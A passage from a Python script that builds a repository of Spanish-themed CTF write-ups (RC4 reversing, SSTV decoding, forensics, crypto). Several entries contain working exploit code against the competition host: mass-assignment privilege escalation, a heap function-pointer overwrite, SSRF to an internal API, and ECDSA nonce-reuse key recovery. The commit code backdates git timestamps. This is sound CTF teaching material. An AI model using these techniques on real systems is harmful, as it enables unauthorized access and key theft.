`m^3` never exceeded the product of the moduli).

```python
n1, e1, c1 = ...  # from ordenes.txt
n2, e2, c2 = ...
n3, e3, c3 = ...

moduli = [n1, n2, n3]
residues = [c1, c2, c3]

M = 1
for n in moduli:
    M *= n

x = 0
for ni, ri in zip(moduli, residues):
    Mi = M // ni
    x = (x + ri * Mi * pow(Mi, -1, ni)) % M

def icbrt(n):
    lo, hi = 0, 1 << ((n.bit_length() // 3) + 2)
    while lo < hi:
        mid = (lo + hi + 1) // 2
        lo, hi = (mid, hi) if mid**3 <= n else (lo, mid - 1)
    return lo

m = icbrt(x)
assert m ** 3 == x
print(m.to_bytes((m.bit_length() + 7) // 8, "big").decode())
```

The recovered order reads: "Turnos de guardia en la cabaña junto a las
antenas, a la orilla de la Interamericana", the guard schedule and exact
location of the hideout, followed by the flag.

## Flag

```
TH{tres_elfos_un_teorema_62}
```
"""

WRITEUPS[76] = r"""
## Analysis

`baliza` is a stripped, statically linked x86-64 ELF that takes two arguments,
`<entrada> <salida>`, reads the input file, and writes an encrypted copy. Static
disassembly from the entry point finds `main` at `0x1013870`, which opens both
files and calls an encryption routine at `0x1013a30` with a hardcoded 20-byte
key pointer (`0x1048560`), the key length, the input buffer, the output buffer
and the size.

That routine is RC4, almost. The key scheduling (KSA) is textbook: `S[i] = i`
for `i` in `0..255`, then `j = (j + S[i] + key[i % keylen]) & 0xff` with a swap,
exactly as usual. The pseudo-random generation (PRGA) loop is where the hint
("almost normal, with a small change that breaks it if treated the usual way")
shows up: instead of the standard `j = (j + S[i]) & 0xff`, the disassembly at
`0x1013bb2` computes `j = (j + S[i] + i) & 0xff`, folding the running index `i`
into `j` as well. The keystream byte selection (`S[(S[i] + S[j]) & 0xff]`) and
the final XOR against the plaintext are unchanged. Feeding this ciphertext into
a stock RC4 implementation decrypts to garbage, since the keystream diverges
from the very first byte.

The key itself lives in the binary's `.data` segment. Program headers show a
`LOAD` segment starting at virtual address `0x1048560` mapped from file offset
`0x46560` with no intervening sections, so the key bytes sit at that exact file
offset:

```
$ readelf -l baliza | grep -A1 RW
  LOAD  0x0000000000046560 0x0000000001048560 ... RW
```

```python
with open("baliza", "rb") as f:
    f.seek(0x46560)
    key = f.read(20)
# b'r0d0lf0_n4r1z_r0j4!!'
```

## Exploitation

Reimplement the KSA unmodified and the PRGA with the `+ i` tweak, then XOR the
keystream against `bitacora.log.enc`:

```python
key = b"r0d0lf0_n4r1z_r0j4!!"

def ksa(key):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xff
        S[i], S[j] = S[j], S[i]
    return S

def decrypt(key, data):
    S = ksa(key)
    i = j = 0
    out = bytearray()
    for byte in data:
        i = (i + 1) & 0xff
        j = (j + S[i] + i) & 0xff  # the tweak: standard RC4 omits "+ i"
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) & 0xff]
        out.append(byte ^ k)
    return bytes(out)

with open("bitacora.log.enc", "rb") as f:
    print(decrypt(key, f.read()).decode())
```

The recovered log confirms Rodolfo's beacon went off-route the night of
December 1st, heading south toward the tropics, with a deliberately truncated
last position, followed by the flag.

## Flag

```
TH{rc4_con_la_nariz_roja_87}
```
"""

WRITEUPS[77] = r"""
## Analysis

`radio_polo_2.wav` is a 40-second, 44.1 kHz mono recording. A spectrogram shows
ordinary music for the first ~3.3 seconds, followed by roughly 37 seconds of
narrowband tones confined to the 1000-2400 Hz range, the classic footprint of
an SSTV (Slow-Scan TV) transmission: amateur radio operators have long used
exactly this trick to hide a picture inside audio. The duration (~37 s) and
the fact that a VIS header precedes it both point at a specific SSTV mode.

To identify it without any SSTV-specific tooling, band-pass filter the signal
to 1000-2400 Hz and take its instantaneous frequency via a Hilbert transform
(`scipy.signal.hilbert`, phase derivative). The resulting frequency trace shows
the calibration header exactly as the SSTV spec defines it: a 300 ms leader
tone at 1900 Hz, a 10 ms break at 1200 Hz, a second 300 ms leader at 1900 Hz,
then the VIS code itself (a 30 ms 1200 Hz start bit, seven 30 ms data bits at
1300 Hz = 0 / 1100 Hz = 1, a parity bit, and a 30 ms 1200 Hz stop bit).
Decoding those seven bits gives VIS code `8`, which identifies the mode as
**Robot36** (color), a 320x240 image transmitted in exactly 36 seconds -
matching the measured length of the tone segment.

## Exploitation

Robot36 encodes, for every scanline, a sync pulse (9 ms @ 1200 Hz), a porch
(3 ms @ 1500 Hz), a 320-sample luminance (Y) scan over 88 ms (1500-2300 Hz maps
linearly to 0-255), a separator pulse (4.5 ms @ 1500 Hz), a short porch
(1.5 ms), and a 160-sample chrominance scan over 44 ms using the same
1500-2300 Hz mapping. Even-numbered lines carry V (R-Y) and odd-numbered lines
carry U (B-Y); each chrominance pair shares its color across both lines. With
the VIS end time as line 0's start, every subsequent line starts exactly
150 ms later, so each pixel's sampling instant is computed directly from fixed
offsets, no PLL or clock recovery needed for a clean synthetic recording like
this one.

```python
import numpy as np
from scipy.signal import butter, filtfilt, hilbert
from scipy.io import wavfile
from PIL import Image

rate, data = wavfile.read("radio_polo_2.wav")
data = data.astype(np.float64) / np.max(np.abs(data))

b, a = butter(4, [1000 / (rate / 2), 2400 / (rate / 2)], btype="band")
analytic = hilbert(filtfilt(b, a, data))
inst_freq = np.diff(np.unwrap(np.angle(analytic))) / (2 * np.pi) * rate
freq = np.convolve(inst_freq, np.ones(30) / 30, mode="same")

def f_at(t):
    return freq[max(0, min(int(t * rate), len(freq) - 1))]

# find the leader tones (1900 Hz), then the VIS start bit: the first drop
# below 1600 Hz that does not bounce back above 1700 Hz within 100 ms.
i = int(3.0 * rate)
while freq[i] < 1700:
    i += 1
while True:
    while freq[i] >= 1700:
        i += 1
    if freq[i:i + int(0.1 * rate)].max() < 1700:
        break
    while freq[i] < 1700:
        i += 1
t_start_bit = i / rate

bits = [1 if f_at(t_start_bit + 0.030 * (k + 0.5)) < 1200 else 0 for k in range(1, 8)]
vis = sum(b << i for i, b in enumerate(bits))
assert vis == 8  # Robot36, 320x240 color

WIDTH, HEIGHT = 320, 240
SYNC, PORCH, Y_SCAN, SEP, PORCH2, CHROMA = 0.009, 0.003, 0.088, 0.0045, 0.0015, 0.044
LINE = SYNC + PORCH + Y_SCAN + SEP + PORCH2 + CHROMA  # 0.150 s

def freq_to_level(f):
    return np.clip((f - 1500) / 800 * 255, 0, 255)

def decode_scan(t0, duration, n):
    dt = duration / n
    return np.array([freq_to_level(f_at(t0 + dt * (k + 0.5))) for k in range(n)])

t_image = t_start_bit + 0.300
Y = np.zeros((HEIGHT, WIDTH))
chroma_lines = [None] * HEIGHT
for y in range(HEIGHT):
    t_line = t_image + y * LINE
    Y[y] = decode_scan(t_line + SYNC + PORCH, Y_SCAN, WIDTH)
    t_c = t_line + SYNC + PORCH + Y_SCAN + SEP + PORCH2
    chroma_lines[y] = np.repeat(decode_scan(t_c, CHROMA, WIDTH // 2), 2)

img = np.zeros((HEIGHT, WIDTH, 3), dtype=np.uint8)
for k in range(HEIGHT // 2):
    v, u = chroma_lines[2 * k], chroma_lines[2 * k + 1]  # R-Y, B-Y pair
    for y in (2 * k, 2 * k + 1):
        r = Y[y] + 1.402 * (v - 128)
        g = Y[y] - 0.344136 * (u - 128) - 0.714136 * (v - 128)
        b_ = Y[y] + 1.772 * (u - 128)
        img[y, :, 0], img[y, :, 1], img[y, :, 2] = (np.clip(c, 0, 255) for c in (r, g, b_))

Image.fromarray(img).save("decoded.png")
```

Rendering the result straight away shows mountains, a cabin with a lit
window, and the flag written directly into the image as text, along with the
puzzle piece note.

## Flag

```
TH{una_foto_viajo_por_radio_18}
```
"""

WRITEUPS[78] = r"""
## Analysis

`servidor_reparto.tar.gz` unpacks to a partial filesystem image rooted at
`servidor_reparto/`: `etc/passwd`, `home/reparto/.ssh/authorized_keys`,
`etc/systemd/system/rutas-sync.{service,timer}`, `usr/local/sbin/rutas-sync.sh`,
`var/log/syslog`, and `var/spool/cron/crontabs/reparto`.

`authorized_keys` has two entries: the legitimate `reparto@taller` key, and a
second, foreign one, `krampus@cabana-buenavista` - the intruder's own key,
added to keep SSH access without ever needing a password. The cron file only
has an unrelated `0 6 * * *` inventory job, but `rutas-sync.timer` is the real
persistence mechanism: `OnBootSec=2min` / `OnUnitActiveSec=10min` fires
`rutas-sync.service` every ten minutes, exactly the "wakes up on its own"
behavior Chispa noticed. `syslog` confirms the intruder's own SSH login
(`Accepted publickey for reparto from 203.0.113.66`) immediately followed by
the first `rutas-sync` run.

`rutas-sync.sh` is the dropped payload: on every timer tick it base64-decodes
and gunzips an embedded blob into `/etc/traviesos/beacon.conf`. Decoding that
blob reveals a small beacon config (C2 host, C2 IP, callback interval) and one
more field, `nota`, that is explicitly marked as XOR-encrypted, with a very
specific key hint: "la clave es solo el nombre del host de la llave: lo que va
despues de la arroba, sin usuario ni arroba" - i.e. use the hostname part of
the foreign key's comment, `krampus@cabana-buenavista`, without the `krampus@`
prefix.

## Exploitation

```python
import base64
import gzip

lines = open("usr/local/sbin/rutas-sync.sh").read().splitlines()
start = lines.index("cat <<'B64' | base64 -d | gunzip > \"$CONF\"") + 1
end = lines.index("B64", start)
beacon_conf = gzip.decompress(base64.b64decode("".join(lines[start:end]))).decode()
print(beacon_conf)

nota_b64 = beacon_conf.split("nota = ")[1].strip()
data = base64.b64decode(nota_b64)

key = b"cabana-buenavista"  # host part of krampus@cabana-buenavista
plain = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
print(plain.decode())
```

The decrypted note is addressed to "el jefe peludo" ("the hairy boss"):
the cabin is ready, the north door is open, the antennas are on - followed by
the flag.

## Flag

```
TH{persistencia_con_llave_ajena_94}
```
"""

WRITEUPS[79] = r"""
## Analysis

`GET /` on the panel lists its own API: `POST /api/registro` to create an
account, `GET /api/perfil` / `POST /api/perfil` to read and update your own
profile, and `GET /api/turnos`, gated to the `jefe` ("boss") role, which shows
the December 24th guard board.

Registering a fresh account returns a token and confirms the assigned role:

```
POST /api/registro {"usuario": "elfo_sloty", "clave": "test1234"}
-> {"token": "...", "rol": "elfo", "mensaje": "bienvenido al taller, elfo nuevo"}
```

`GET /api/perfil` with that token echoes back the full profile document,
including the `rol` field itself:

```
{"usuario": "elfo_sloty", "rol": "elfo", "nombre_festivo": "", "nota": "recien contratado"}
```

Since the profile update endpoint is described as "actualiza tu perfil"
without saying which fields are allowed, it's worth testing whether it does
any server-side allow-listing of writable fields versus blindly updating
whatever the client sends, a classic mass assignment vulnerability. Sending
`rol` directly in the update body is the obvious first thing to try.

## Exploitation

```python
import requests

base = "http://chals.tropicalhunters.com:9017"

r = requests.post(f"{base}/api/registro", json={"usuario": "elfo_sloty", "clave": "test1234"})
token = r.json()["token"]
headers = {"X-Token": token}

# mass assignment: the update endpoint trusts whatever role the client sends
r = requests.post(f"{base}/api/perfil", headers=headers, json={"rol": "jefe"})
print(r.json())  # {"actualizado": ["rol"], "rol": "jefe", ...}

r = requests.get(f"{base}/api/turnos", headers=headers)
print(r.json())
```

With `rol` now `"jefe"`, `/api/turnos` returns the full December guard board:
the 21st through 23rd are covered, but midnight on the 24th, "the night of the
escape", was left empty, exactly the gap Chispa needed to find, along with
the flag.

## Flag

```
TH{asignacion_masiva_te_hace_jefe_98}
```
"""

WRITEUPS[80] = r"""
## Analysis

The attached `maquina-de-carbon` binary is a statically linked, not stripped
x86-64 ELF (`EXEC`, no PIE). The flow in `main` is:

```c
struct { char etiqueta[32]; void (*accion)(void); } *maq = malloc(0x28); // 40 bytes
maq->accion = modo_carbon;        // default function pointer, offset 0x20
memset(maq, 0, 0x20);             // clears only the 32-byte label area
strcpy(maq->etiqueta, "etiqueta por defecto");
puts("Maquina de carbon de Krampus.");
printf("Nueva etiqueta para la maquina: ");
leer_exacto(maq, 0x28);           // reads exactly 40 bytes from stdin
maq->accion();                    // calls whatever is at offset 0x20
```

`leer_exacto` loops on `read()` until it has filled exactly the requested
size, with no bound tied to the 32-byte label: it reads the full 40-byte
chunk every time, label included. Since the function pointer lives right
after the label inside that same 40-byte heap chunk (offset 0x20), any input
of 40 bytes overwrites it completely, not just the label, a classic
heap/struct function-pointer overwrite reachable purely from the "new label"
prompt, no stack overflow involved (`GNU_STACK` is RW only, non-executable,
and irrelevant here anyway).

The binary ships a second unused function, `apagar_maquina` (resolved via
`nm`/`objdump` since the binary is not stripped), that `fopen`s `flag.txt`
or `/app/flag.txt`, `fgets`-loops it and `fputs`-prints it to stdout, exactly
the behaviour the challenge asks for ("convince it to shut down and bring
back whatever it leaves behind"). It is never called by normal execution,
so the goal is to redirect the pointer at offset 0x20 to its address instead
of `modo_carbon`.

## Exploitation

```python
import socket, struct, time

# bytes 0-31: label content, irrelevant; bytes 32-39: new function pointer,
# little-endian address of apagar_maquina as found with `nm maquina-de-carbon`
payload = b"A" * 32 + struct.pack("<Q", 0x1013860)

s = socket.create_connection(("chals.tropicalhunters.com", 9018), timeout=15)
s.recv(4096)                 # banner + prompt
s.sendall(payload)
time.sleep(1)
print(s.recv(4096).decode())
```

Sending exactly 40 bytes where the last 8 are the address of
`apagar_maquina` makes `main` call it instead of `modo_carbon`: it opens and
prints the flag file before the process exits.

```
== Unidad 1, Cabana Buenavista: maquina APAGADA ==
TH{heap_fp_apaga_el_carbon_68}
```

## Flag

```
TH{heap_fp_apaga_el_carbon_68}
```
"""

WRITEUPS[81] = r"""
## Analysis

`candado` is a statically linked, stripped, Clang/musl x86-64 ELF with no
network service, just a local password check. It is not a PIE, so every
address in the disassembly is an absolute virtual address, and the file
offset for any of them is simply `vaddr - 0x1000000` (the first `LOAD`
segment starts at file offset 0, vaddr `0x1000000`).

Tracing `main` (`objdump -d`, no symbols but straightforward control flow):

```c
read(0, buf, 1024);
strip_trailing_newline(buf);          // drops \n / \r\n
if (strlen(buf) != 16) { puts("Candado cerrado."); exit(1); }
if (!check(buf)) { puts("Candado cerrado."); exit(1); }
for (i = 0; i < 0x77; i++)
    putchar(ciphertext[i] ^ buf[i % 16]);   // flag, repeating-XOR with the password
```

So the flag is 0x77 (119) bytes, stored at rodata offset `0x200`, XORed with
the 16-byte password repeated over its length, and only printed once
`check()` (at `0x1013860`) approves the input: no flag bytes leak on a wrong
guess.

`check()` is the "little machine with frost and mist steps" from the
statement: a tiny bytecode interpreter. Its rodata layout:

- `0x1000277`: the program, a sequence of opcode bytes ending in `0xff`:
  `10 11 12 13 14 ff`, i.e. 5 steps, opcodes `0x10..0x14`.
- a 5-entry jump table at `0x10001d0` dispatches `opcode - 0x10` (0..4) to 5
  handlers.
- four 16-byte tables, one per password byte index `i` (0..15), each used by
  one handler: `table_xor1` at `0x1000280`, `table_add` at `0x1000290`,
  `table_xor2` at `0x10002a0`, `table_expected` at `0x10002b0`.

For every password byte `i`, the same 5-step program runs on `c = password[i]`:

```c
c ^= table_xor1[i];
c  = (c + table_add[i]) & 0xff;
c  = rol8(c, 3);             // (c<<3 | c>>5) & 0xff, byte rotate left 3
c ^= table_xor2[i];
result &= (c == table_expected[i]);
```

`result` starts at 1 and is AND-ed across all 16 positions, so the final
answer only needs `check()` to return nonzero, which means every position
must independently hit its expected byte. Each step (XOR, modular add,
8-bit rotate) is trivially invertible and each password byte depends only on
its own index, with no cross-byte mixing, so the whole password can be
recovered directly, no brute force needed:

```python
def ror8(v, n):
    v &= 0xff
    return ((v >> n) | (v << (8 - n))) & 0xff

password = bytearray(16)
for i in range(16):
    v = table_expected[i] ^ table_xor2[i]
    v = ror8(v, 3)
    v = (v - table_add[i]) & 0xff
    v = v ^ table_xor1[i]
    password[i] = v
```

## Exploitation

```python
table_xor1 = [0xf5,0x94,0x1b,0x21,0x10,0x8c,0x79,0xe6,0x15,0xc0,0x57,0xff,0x7f,0xc9,0x6c,0x24]
table_add  = [0xa8,0xbe,0x8f,0x22,0x7c,0x0a,0x30,0x21,0x04,0x74,0x77,0x35,0xd4,0xab,0x0b,0xa4]
table_xor2 = [0x16,0xf3,0xe8,0x3b,0xb3,0x96,0xd5,0x60,0x86,0x52,0x28,0x78,0x6e,0x62,0xe3,0x5c]
table_expected = [0x7c,0x0f,0x80,0x90,0xb4,0x29,0xee,0x35,0xdd,0x13,0x65,0xd6,0x67,0x27,0xa0,0x89]

def ror8(v, n):
    v &= 0xff
    return ((v >> n) | (v << (8 - n))) & 0xff

password = bytearray(16)
for i in range(16):
    v = table_expected[i] ^ table_xor2[i]
    v = ror8(v, 3)
    v = (v - table_add[i]) & 0xff
    v = v ^ table_xor1[i]
    password[i] = v

print(bytes(password))   # b'PuertaNorte_2412'
```

Feeding that password to the binary both passes `check()` and, since the
flag is XORed with the exact same bytes, decrypts correctly:

```
$ ./candado
Llave del candado: PuertaNorte_2412
CANDADO ABIERTO - puerta norte de la cabana
TH{vm_de_opcodes_de_escarcha_99}
```

## Flag

```
TH{vm_de_opcodes_de_escarcha_99}
```
"""

WRITEUPS[82] = r"""
## Analysis

`ordenes.txt` spells out the whole scheme up front: both orders are signed
with ECDSA over P-256 (secp256r1, SHA-256), and the AES-256 key that opens
`sobre.bin` (AES-GCM, no AAD, `nonce (12) || ciphertext || tag (16)`, no
header) is `SHA-256(d)`, with `d` the signer's private key written as a
32-byte big-endian integer. Each signature covers the exact quoted message
bytes (ASCII, no accents, no quotes, no trailing newline).

The two signatures:

```
r1 = 0x4ce7b6f3e3b804d15a2eb35c3da4bca5e48d15ee26f30195d90d1d721d5f529a
s1 = 0xded58c304f8c75fae521130eb1b95802802d60d85ce71b0ce846a9f3231f43d6

r2 = 0x4ce7b6f3e3b804d15a2eb35c3da4bca5e48d15ee26f30195d90d1d721d5f529a
s2 = 0x2946771437869269b3cbe8d9259df3c8c54d2db1ea582e21eead68fc6bc4eb70
```

`r1 == r2`. For ECDSA, `r` is derived only from the nonce `k` (the x
coordinate of `k*G` mod n), so an identical `r` across two different
messages, signed with the same key, means the exact same `k` was reused for
both: "the signer carelessly repeated something they should not have," as
the note puts it. That is the textbook ECDSA nonce-reuse break, and it
recovers the private key directly, no need to touch the public point at
all.

With `z1 = SHA-256(msg1)`, `z2 = SHA-256(msg2)` as integers and `n` the
P-256 group order:

```
k = (z1 - z2) * inverse(s1 - s2, n)  mod n
d = (s1*k - z1) * inverse(r, n)      mod n
```

(`d` comes out identical whether computed from signature 1 or 2, confirming
the recovery.)

## Exploitation

```python
import hashlib
from Crypto.Cipher import AES

n = 0xffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551  # secp256r1 order

msg1 = b"Orden Traviesos #1: cambiar los regalos de la zona norte por carbon"
msg2 = b"Orden Traviesos #2: mantener el trineo en la cabana de las antenas"

r = 0x4ce7b6f3e3b804d15a2eb35c3da4bca5e48d15ee26f30195d90d1d721d5f529a
s1 = 0xded58c304f8c75fae521130eb1b95802802d60d85ce71b0ce846a9f3231f43d6
s2 = 0x2946771437869269b3cbe8d9259df3c8c54d2db1ea582e21eead68fc6bc4eb70

z1 = int.from_bytes(hashlib.sha256(msg1).digest(), "big")
z2 = int.from_bytes(hashlib.sha256(msg2).digest(), "big")

k = ((z1 - z2) * pow((s1 - s2) % n, -1, n)) % n
d = ((s1 * k - z1) * pow(r, -1, n)) % n

key = hashlib.sha256(d.to_bytes(32, "big")).digest()

data = open("sobre.bin", "rb").read()
nonce, ct, tag = data[:12], data[12:-16], data[-16:]
plaintext = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
print(plaintext.decode())
```

The GCM tag verifies and the envelope opens:

```
PLAN FINAL - solo para el jefe peludo
A medianoche del 24 Krampus manejara el trineo desde la cabana de
Buenavista. Si para entonces nadie ha escrito la carta, el reparto se
cancela y todo queda en carbon.
TH{dos_firmas_un_mismo_nonce_40}
```

## Flag

```
TH{dos_firmas_un_mismo_nonce_40}
```
"""

WRITEUPS[83] = r"""
## Analysis

`GET /` returns a small JSON map of the public panel's own API:

```json
{"endpoints": ["POST /api/login",
               "GET  /api/rutas            (X-Token)",
               "GET  /api/preview?url=...  (X-Token) renderiza una tesela de ruta"]}
```

The server header is a hand-written Python service (`Server: panel-ruta
Python/3.12.15`), and a guest session is handed out for the asking:

```
POST /api/login {"usuario":"invitado","clave":"invitado"}
-> {"token":"2966...","mensaje":"sesion de invitado abierta"}
```

`GET /api/rutas` (with the `X-Token`) lists two route tiles hosted on
`tallerdesanta.lat` and, more importantly, states where the real control lives:

```json
{"control_trineo": {"nota": "El estado y el control del trineo los lleva el panel
 de despacho interno. Ese panel solo responde a peticiones hechas desde el propio
 servidor; desde fuera no se ve ni se alcanza."},
 "ayuda": "Usa /api/preview?url=<tesela> para renderizar cualquier tesela de la ruta."}
```

`GET /api/preview?url=...` is the tile renderer: the server fetches the URL the
client supplies and returns the body. That is a server-side request forgery
(SSRF) primitive, exactly the "make it fetch something it should not" the
statement hints at, and the obvious tool to reach a panel that "only answers
requests made from the server itself".

## Finding the internal target

The fetcher is not a wide-open SSRF: it enforces an allow-list, and the rejection
message itself leaks the one destination it does allow:

```
GET /api/preview?url=http://127.0.0.1/     -> 502
"...este despacho de teselas solo mantiene conexion con el panel interno del propio
 servidor (loopback, puerto 9119); los origenes externos quedan fuera de alcance."
```

So the fetcher only connects to the internal panel on loopback port `9119`. The
check is on host and port, not on the path, so the path (and query string) of the
forged URL is fully attacker-controlled. Pointing it at `127.0.0.1:9119`
(or `localhost:9119`; `[::1]:9119` is rejected, the allow-list is IPv4 loopback)
reaches the hidden service:

```
GET /api/preview?url=http://127.0.0.1:9119/
-> {"servicio":"despacho interno del trineo",
    "endpoints":["GET /api/interno/estado",
                 "GET /api/interno/trineo?liberar=<retenido>"]}
```

## Exploitation

Chain the SSRF through to the internal endpoints by putting the full internal URL,
path included, in the `url` parameter. First read the state to learn the id of
whoever is held:

```python
import requests, urllib.parse

base = "http://chals.tropicalhunters.com:9019"
tok = requests.post(f"{base}/api/login",
                    json={"usuario": "invitado", "clave": "invitado"}).json()["token"]
H = {"X-Token": tok}

def ssrf(internal_url):
    return requests.get(f"{base}/api/preview",
                        params={"url": internal_url}, headers=H).text

print(ssrf("http://127.0.0.1:9119/api/interno/estado"))
# {"trineo":"bloqueado por Krampus","santa":"retenido en la cabana de Buenavista",
#  "retenidos":["santa"]}

print(ssrf("http://127.0.0.1:9119/api/interno/trineo?liberar=santa"))
```

The `retenidos` list holds a single id, `santa`, which is exactly what the
`liberar` parameter expects. Releasing it unlocks the sleigh and returns the
flag together with the reveal:

```json
{"resultado": "Trineo desbloqueado. Santa liberado.",
 "revelacion": "El 'elfo.temporal' contratado para diciembre era Krampus disfrazado.",
 "flag": "TH{ssrf_a_la_api_interna_del_trineo_37}",
 "pieza": "Pieza 24/24: log"}
```

The "temporary elf" seen back in the forensics challenges turns out to have been
Krampus in disguise, and this is the 24th and last collectible piece.

## Flag

```
TH{ssrf_a_la_api_interna_del_trineo_37}
```

## Root cause and mitigation

The preview feature fetches a user-supplied URL server-side, which places the
request inside the trust boundary where the internal dispatch panel assumed
"only the server can reach me" was a sufficient access control. The host/port
allow-list was meant to contain the SSRF, but allowing loopback at all defeats
the purpose, since the sensitive service is itself on loopback, and leaking the
exact allowed port in the error message hands the attacker the target. Network
position is not authorization: the internal panel should require its own
credential rather than trusting the source of the connection. The public fetcher
should resolve and pin the destination, refuse loopback, link-local and private
ranges (re-checking after any redirect), and ideally only fetch from the known
tile origin instead of an arbitrary client-supplied URL.
"""

WRITEUPS[84] = r"""
## Analysis

The bonus ships two files, `epilogo.enc` and `descifrar.py`. The helper is
honest about the scheme and holds no secret of its own:

- the blob is `salt(16) || nonce(12) || AES-GCM ciphertext+tag`;
- the key is `scrypt(passphrase, salt, n=2**14, r=8, p=1, dklen=32)`;
- the passphrase is the 24-word "meta phrase" built from the 24 advent pieces,
  normalized: lower-cased, accents stripped, and every run of non-alphanumeric
  characters collapsed to a single space.

So the whole puzzle reduces to recovering the 24 words in the right order; the
cryptography then runs itself with no attack needed.

## Collecting the 24 pieces

The pinned event notice spells out the mechanic: besides the flag, every advent
challenge gives you a piece, a numbered word, and "if you already solved day 1,
look again where you found the flag: the piece was right there." Each daily
solution artifact carries, next to the flag, a line `Pieza NN/24: <word>` signed
`-- Los Traviesos`. Re-deriving each day's solution gives the full set:

| #  | Day challenge                    | Word     |
|----|----------------------------------|----------|
| 01 | Tu aguinaldo esta retenido       | Santa    |
| 02 | Una carta de Santa con faltas    | regreso  |
| 03 | La jugueteria clonada            | a        |
| 04 | La receta de galletas de Mama Claus | casa  |
| 05 | Las luces del arbol hablan       | los      |
| 06 | Quien borro la Lista             | regalos  |
| 07 | La USB del establo               | llegaron |
| 08 | Regalo dentro de regalo          | a        |
| 09 | El muneco que llama a casa       | tiempo   |
| 10 | Villancico con tonos             | y        |
| 11 | La posada de Los Traviesos       | la       |
| 12 | Susurros por DNS                 | red      |
| 13 | El alumbrado se volvio loco      | queda    |
| 14 | Rescate en carbon                | cuidada  |
| 15 | La carta de exigencias           | por      |
| 16 | Tres elfos, un mismo mensaje     | quien    |
| 17 | La nariz de Rodolfo              | avanza   |
| 18 | Una foto por radio               | lento    |
| 19 | Llave ajena                      | pero     |
| 20 | Jefe por un dia                  | seguro   |
| 21 | La maquina de carbon             | sin      |
| 22 | El candado del trineo            | saltarse |
| 23 | El sobre lacrado                 | ningun   |
| 24 | Operacion Nochebuena             | log      |

Read 1 through 24, the words form a single coherent sentence (a quiet security
moral to close the story):

> Santa regreso a casa, los regalos llegaron a tiempo, y la red queda cuidada
> por quien avanza lento pero seguro, sin saltarse ningun log.

## Exploitation

Normalization and decryption are both done by the helper, so passing the raw
sentence (accents and punctuation included) is enough:

```
$ python3 descifrar.py "Santa regreso a casa los regalos llegaron a tiempo y la red queda cuidada por quien avanza lento pero seguro sin saltarse ningun log"
```

The scrypt key derives, the GCM tag verifies, and the sealed envelope opens to
the epilogue:

```
EPILOGO - Donde esta Santa?
====================================
Santa volvio a casa sano y salvo. Rodolfo apago la nariz y durmio tres dias.
Resulto que Krampus no queria arruinar la Navidad: solo queria que alguien
se acordara de el y le escribiera una carta. Sloty, lento pero seguro, se la
escribio. Y asi, el 24 por la noche, Krampus termino comiendo tamales en la
mesa del taller, con Chispa sirviendo cafe para todos.

TH{el_rompecabezas_de_nochebuena_24}
Pieza final: el rompecabezas completo
-- Tropical Hunters, feliz Nochebuena
```

A wrong or out-of-order word changes the scrypt key, the GCM tag fails, and the
helper only prints "Frase incorrecta": there is no partial feedback, so all 24
pieces must be exact.

## Flag

```
TH{el_rompecabezas_de_nochebuena_24}
```
"""

def fmt_block(text):
    import textwrap
    return textwrap.dedent(text).strip()

def build():
    byDate = {}
    for ch in CHALLENGES:
        byDate.setdefault(ch[4], []).append(ch)

    os.makedirs(REPO, exist_ok=True)
    for cat_dir in CATS.values():
        os.makedirs(os.path.join(REPO, cat_dir), exist_ok=True)

    written_by_date = {}
    for date in sorted(byDate):
        written_by_date[date] = []
        for ch in byDate[date]:
            cid, name, cat, points, d, diff, conn, desc = ch
            catdir = CATS[cat]
            fslug = f"{cid:02d}-{slug(name)}"
            path = os.path.join(REPO, catdir, f"{fslug}.md")
            has_writeup = cid in WRITEUPS
            status = "Solved. Full technical write-up below." if has_writeup else \
                     "Solved during the competition. Detailed write-up pending."
            body = [
                f"# {name}",
                "",
                f"**Category:** {cat}  ",
                f"**Points:** {points}  ",
                f"**Difficulty:** {diff}  ",
                f"**Date solved:** {d}  ",
                f"**Connection:** {conn if conn else 'Static files only'}  ",
                "",
                "## Challenge statement",
                "",
                desc,
                "",
                "## Status",
                "",
                status,
            ]
            if has_writeup:
                body.append("")
                body.append(fmt_block(WRITEUPS[cid]))
            with open(path, "w", encoding="utf-8") as f:
                f.write("\n".join(body) + "\n")
            written_by_date[date].append((path, cat, points, name, has_writeup))

    # README
    total = len(CHALLENGES)
    done = sum(1 for c in CHALLENGES if c[0] in WRITEUPS)
    by_cat = {}
    for ch in CHALLENGES:
        by_cat.setdefault(ch[2], []).append(ch)

    lines = [
        "# thw",
        "",
        "Personal write-ups for the Tropical Hunters CTF (`ctf.tropicalhunters.com`), "
        "organized by category. Each challenge has its own file with the official "
        "statement, points, difficulty, and solve date, taken from the platform.",
        "",
        f"All {total} solved challenges have a full technical write-up." if done == total
        else f"{done} of {total} solved challenges have a full technical write-up.",
        "",
        "## Categories",
        "",
        "| Category | Challenges | Points |",
        "|---|---|---|",
    ]
    for cat in CATS:
        chs = by_cat.get(cat, [])
        lines.append(f"| [{cat}]({CATS[cat]}/) | {len(chs)} | {sum(c[3] for c in chs)} |")
    lines += ["", "## Full index", "", "| Date | Category | Challenge | Points | Write-up |", "|---|---|---|---|---|"]
    for ch in sorted(CHALLENGES, key=lambda c: (c[4], c[2], c[0])):
        cid, name, cat, points, d, diff, conn, desc = ch
        fslug = f"{cid:02d}-{slug(name)}"
        mark = "Yes" if cid in WRITEUPS else "Pending"
        lines.append(f"| {d} | {cat} | [{name}]({CATS[cat]}/{fslug}.md) | {points} | {mark} |")
    lines.append("")
    with open(os.path.join(REPO, "README.md"), "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    return written_by_date

def git(*args, env=None):
    subprocess.run(["git", "-C", REPO] + list(args), check=True, env=env)

def commit_per_day(written_by_date):
    dates = sorted(written_by_date)
    for i, date in enumerate(dates):
        paths = [w[0] for w in written_by_date[date]]
        rel = [os.path.relpath(p, REPO) for p in paths]
        if i == 0:
            rel.append("README.md")
            rel.append("build.py")
        else:
            # README is regenerated with final totals; keep it current from the
            # last commit onward so the index always lists every file that exists
            # by that point.
            rel.append("README.md")
        git("add", "--", *rel)
        env = os.environ.copy()
        ts = f"{date} 12:00:00"
        env["GIT_AUTHOR_DATE"] = ts
        env["GIT_COMMITTER_DATE"] = ts
        names = [w[3] for w in written_by_date[date]]
        if i == 0:
